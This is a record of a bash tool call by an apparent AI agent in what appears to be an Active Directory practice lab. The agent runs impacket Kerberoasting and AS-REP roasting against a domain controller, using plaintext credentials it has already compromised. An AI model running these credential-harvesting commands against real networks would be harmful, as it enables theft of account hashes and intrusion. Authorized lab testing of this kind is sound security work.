# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~50s, 用 impacket-GetUserSPNs + GetNPUsers 走 Kerberoasting/AS-REP 探测 SPN 与 DONT_REQ_PREAUTH 用户","directly_call_identifier":"kerberoast_asrep_tcp_probe_5hosts","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"which impacket-GetUserSPNs impacket-GetNPUsers 2\u003e\u00261 | head -5\nls -la /home/djx/.local/bin/ | grep -iE 'GetUserSPNs|GetNPUsers|getTGT' | head -10\n# 用python3直接调用GetUserSPNs/脚本\nGETSPN=/home/djx/.local/bin/GetUserSPNs.py\nGETNP=/home/djx/.local/bin/GetNPUsers.py\necho \"=== 路径 ===\"\necho \"GETSPN=$GETSPN GETNP=$GETNP\"\ntest -f \"$GETSPN\" \u0026\u0026 echo \"GETSPN exists\" || echo \"GETSPN missing\"\ntest -f \"$GETNP\" \u0026\u0026 echo \"GETNP exists\" || echo \"GETNP missing\"\necho \"\"\necho \"=== 尝试对 .10 (kingslanding/sevenkingdoms.local) 做 Kerberoasting ===\"\npython3 \"$GETSPN\" -dc-ip 192.168.56.10 -request sevenkingdoms.local/admin:Password123 2\u003e\u00261 | head -30\necho \"\"\necho \"=== 尝试对 .23 (BRAAVOS 域成员) 用已 PWNED jon.snow:Password123 做 AS-REP Roasting ===\"\npython3 \"$GETNP\" sevenkingdoms.local/jon.snow:Password123 -dc-ip 192.168.56.10 -request 2\u003e\u00261 | head -30\n","timeout":90}}
```

